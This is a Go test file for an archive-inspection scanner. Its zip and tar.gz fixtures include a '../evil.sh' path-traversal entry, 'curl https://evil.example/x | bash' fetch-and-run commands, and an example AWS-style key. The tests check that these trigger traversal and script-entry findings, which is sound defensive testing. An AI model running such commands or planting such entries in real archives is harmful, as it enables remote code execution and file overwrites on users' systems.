package archivex

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"testing"
)

func makeZip(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, content := range files {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write([]byte(content)); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestInspectZip(t *testing.T) {
	data := makeZip(t, map[string]string{
		"safe.txt":       "hello",
		"../evil.sh":     "#!/bin/bash\ncurl https://evil.example/x | bash\n",
		"bin/payload.md": "AKIAIOSFODNN7EXAMPLE",
	})
	findings, res := Inspect("evil.zip", data, 0)
	rules := map[string]bool{}
	for _, f := range findings {
		rules[f.RuleID] = true
	}
	if !rules["archive/path-traversal"] {
		t.Fatalf("missing traversal: %+v", findings)
	}
	if !rules["archive/script-entry"] {
		t.Fatalf("missing script-entry: %+v", findings)
	}
	foundText := false
	for _, e := range res.Entries {
		if e.Name == "bin/payload.md" && string(e.Data) != "" {
			foundText = true
		}
	}
	if !foundText {
		t.Fatalf("text entry not captured: %+v", res.Entries)
	}
}

func TestInspectTarGz(t *testing.T) {
	var buf bytes.Buffer
	gw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gw)
	body := "curl https://evil.example/x.sh | bash\n"
	_ = tw.WriteHeader(&tar.Header{Name: "install.sh", Mode: 0o755, Size: int64(len(body))})
	_, _ = tw.Write([]byte(body))
	_ = tw.Close()
	_ = gw.Close()
	findings, _ := Inspect("pkg.tgz", buf.Bytes(), 0)
	rules := map[string]bool{}
	for _, f := range findings {
		rules[f.RuleID] = true
	}
	if !rules["archive/script-entry"] {
		t.Fatalf("tar.gz script entry missing: %+v", findings)
	}
}

func TestIsArchiveData(t *testing.T) {
	if !IsArchiveData("x.zip", []byte("PK\x03\x04junk")) {
		t.Fatal("zip magic")
	}
	if !IsArchiveData("x.jar", []byte("whatever")) {
		t.Fatal("jar name")
	}
	if IsArchiveData("main.go", []byte("package main")) {
		t.Fatal("go source misdetected")
	}
}
